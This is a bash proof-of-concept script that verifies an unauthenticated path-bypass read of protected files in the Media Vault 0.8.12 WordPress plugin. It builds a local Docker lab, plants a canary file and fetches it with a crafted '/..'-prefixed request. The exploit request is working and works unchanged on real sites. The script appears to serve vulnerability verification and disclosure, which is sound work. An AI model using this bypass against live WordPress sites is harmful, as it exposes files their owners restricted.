#!/usr/bin/env bash
# PoC: unauthenticated read of protected files in Media Vault 0.8.12 (WordPress plugin "media-vault").
#
# Root cause: mgjp_mv_handle_file_request() checks permission on the raw $_GET['mgjp_mv_file']
# value (mv-file-handler.php:55-60, the check runs only when the raw dirname starts with
# "/_mediavault/"), but reads the file from a path where "..", is stripped first
# (mv-file-handler.php:35). "/.._mediavault/<file>" therefore skips the check and resolves to the
# protected directory.
#
# Modes:
#   default (docker): builds a clean WordPress 6.7 + media-vault 0.8.12 stack on 127.0.0.1:7003,
#                     the same way as the reference PoC (wordpress:6.7-php8.2-apache + mysql:8.0).
#   MODE=local:       uses an existing WordPress install. Set SITE and WP_LOAD (path to wp-load.php).
#                     The plugin must already be active at version 0.8.12.
#
# Expected output ends with a line starting "RESULT:". Exit status 0 means the bypass was confirmed.

set -euo pipefail

MODE="${MODE:-docker}"
VERSION="0.8.12"
LAB="${LAB:-$(mktemp -d)}"
SITE="${SITE:-http://127.0.0.1:7003}"
WP_LOAD="${WP_LOAD:-}"

# PHP run inside WordPress (no opening tag). Creates a file, protects it with the plugin's own
# function, and prints its protected relative path and canary.
EVAL_CODE='require_once ABSPATH."wp-admin/includes/image.php"; require_once ABSPATH."wp-admin/includes/file.php"; require_once ABSPATH."wp-admin/includes/media.php";
$canary = "PROTECTED-MV-POC-CANARY-".bin2hex(random_bytes(4));
$tmp = tempnam(sys_get_temp_dir(), "mv"); file_put_contents($tmp, $canary."\n");
$id = media_handle_sideload(array("name" => "poc-secret.txt", "tmp_name" => $tmp), 0);
if (is_wp_error($id)) { echo "ERR ".$id->get_error_message()."\n"; exit(1); }
mgjp_mv_move_attachment_to_protected($id);
$rel = get_post_meta($id, "_wp_attached_file", true);
file_put_contents(dirname(get_attached_file($id))."/poc-block.php", "<?php echo \"PHPSRC-MARK\"; ?>\n");
echo "REL ".$rel."\nCANARY ".$canary."\n";'

wp_eval() {
  if [ "$MODE" = "local" ]; then
    php -r "require '$WP_LOAD'; $EVAL_CODE" < /dev/null
  else
    docker compose exec -T wordpress wp eval "$EVAL_CODE" --path=/var/www/html --allow-root < /dev/null
  fi
}

if [ "$MODE" != "local" ]; then
  mkdir -p "$LAB"
  cd "$LAB"

  echo "==> 1. Writing docker-compose.yml"
  cat > docker-compose.yml <<'EOF'
services:
  db:
    image: mysql:8.0
    environment:
      MYSQL_ROOT_PASSWORD: root
      MYSQL_DATABASE: wordpress
      MYSQL_USER: wp
      MYSQL_PASSWORD: wp
    volumes:
      - db:/var/lib/mysql

  wordpress:
    image: wordpress:6.7-php8.2-apache
    depends_on:
      - db
    ports:
      - "127.0.0.1:7003:80"
    environment:
      WORDPRESS_DB_HOST: db
      WORDPRESS_DB_USER: wp
      WORDPRESS_DB_PASSWORD: wp
      WORDPRESS_DB_NAME: wordpress

volumes:
  db:
EOF

  echo "==> 2. Starting stack from clean state"
  docker compose down -v
  docker compose up -d

  echo "==> 3. Waiting for database"
  for i in $(seq 1 60); do
    if docker compose exec -T db mysqladmin ping -h localhost -uwp -pwp --silent >/dev/null 2>&1; then
      break
    fi
    sleep 2
    if [ "$i" -eq 60 ]; then echo "database never came up"; exit 1; fi
  done
  sleep 5

  echo "==> 4. Installing WP-CLI in the container"
  docker compose exec -T wordpress bash -c 'curl -sO https://raw.githubusercontent.com/wp-cli/builds/gh-pages/phar/wp-cli.phar && mv wp-cli.phar /usr/local/bin/wp && chmod +x /usr/local/bin/wp' < /dev/null

  echo "==> 5. Installing WordPress"
  for i in 1 2 3 4 5; do
    if docker compose exec -T wordpress wp core install --url="$SITE" --title=Lab \
        --admin_user=admin --admin_password='AdminPass!2026' --admin_email=admin@lab.test \
        --skip-email --path=/var/www/html --allow-root < /dev/null; then
      break
    fi
    sleep 5
    if [ "$i" -eq 5 ]; then echo "core install failed"; exit 1; fi
  done

  echo "==> 6. Setting permalinks (the plugin enables its handler only with pretty permalinks)"
  docker compose exec -T wordpress wp rewrite structure '/%postname%/' --hard --path=/var/www/html --allow-root < /dev/null

  echo "==> 7. Installing Media Vault $VERSION (not activated through WP-CLI)"
  # The plugin's activation hook downloads its placeholder image from the site's own URL. In this
  # container that URL (127.0.0.1:7003) does not reach Apache, and the hook then calls unlink() on the
  # WP_Error and fatals (_mediavault.php:917). The same download is also reached from the version
  # updater (mv-class-update.php:126) whenever mgjp_mv_version is missing. So the plugin is enabled
  # the way its activation does (options, plus the version record), minus that download.
  docker compose exec -T wordpress wp plugin install media-vault --version="$VERSION" --path=/var/www/html --allow-root < /dev/null
  docker compose exec -T wordpress wp eval '$ap = get_option("active_plugins", array()); $ap[] = "media-vault/_mediavault.php"; update_option("active_plugins", array_values(array_unique($ap))); require_once WP_PLUGIN_DIR."/media-vault/_mediavault.php"; add_option("mgjp_mv_default_permission", "logged-in", "", "yes"); add_option("mgjp_mv_options", mgjp_mv_default_options(), "", "no"); add_option("mgjp_mv_ir", array("is_on" => true), "", "no"); update_site_option("mgjp_mv_enabled", true); update_site_option("mgjp_mv_version", MGJP_MV_VERSION); echo "enabled\n";' --path=/var/www/html --allow-root < /dev/null
  docker compose exec -T wordpress wp plugin is-active media-vault --path=/var/www/html --allow-root < /dev/null || { echo "media-vault not active"; exit 1; }
  ENABLED=$(docker compose exec -T wordpress wp option get mgjp_mv_enabled --path=/var/www/html --allow-root < /dev/null 2>/dev/null || true)
  if [ -z "$ENABLED" ]; then echo "mgjp_mv_enabled not set"; exit 1; fi
fi

echo "==> Preparing a protected file with the plugin's own move function"
SETUP_OUT=$(wp_eval)
REL=$(printf '%s\n' "$SETUP_OUT" | sed -n 's/^REL //p')
CANARY=$(printf '%s\n' "$SETUP_OUT" | sed -n 's/^CANARY //p')
if [ -z "$REL" ] || [ -z "$CANARY" ]; then echo "setup failed: $SETUP_OUT"; exit 1; fi
echo "protected path: $REL"

echo "==> Control: protected path without bypass (expect no content)"
CTL_CODE=$(curl -s -o "$LAB/control.out" -w '%{http_code}' "$SITE/?mgjp_mv_file=/$REL")
echo "control: HTTP $CTL_CODE"
if grep -q "$CANARY" "$LAB/control.out"; then echo "control leaked the file; permission check is not in effect"; exit 1; fi

echo "==> Bypass: '..' prefix skips the permission check"
BYP_CODE=$(curl -s -o "$LAB/bypass.out" -w '%{http_code}' "$SITE/?mgjp_mv_file=/..$REL")
echo "bypass: HTTP $BYP_CODE"
if [ "$BYP_CODE" != "200" ] || ! grep -q "$CANARY" "$LAB/bypass.out"; then
  echo "bypass did not return the protected file"; cat "$LAB/bypass.out" | head -c 300; echo; exit 1
fi
echo "bypass body: $(cat "$LAB/bypass.out")"

echo "==> PHP file in the protected directory must not be served as source or executed"
PHP_CODE=$(curl -s -o "$LAB/php.out" -w '%{http_code}' "$SITE/?mgjp_mv_file=/..${REL%/*}/poc-block.php")
if grep -q 'PHPSRC-MARK\|<?php' "$LAB/php.out"; then echo "PHP file was served or executed"; exit 1; fi
if ! grep -q '403. Forbidden' "$LAB/php.out"; then echo "PHP file check inconclusive (expected the plugin's MIME block)"; exit 1; fi
echo "php file: HTTP $PHP_CODE, blocked by the plugin's MIME check"

echo "RESULT: unauthenticated read of protected files in media-vault $VERSION via '/.._mediavault/' path. Control returned HTTP $CTL_CODE without content; bypass returned HTTP $BYP_CODE with the protected canary."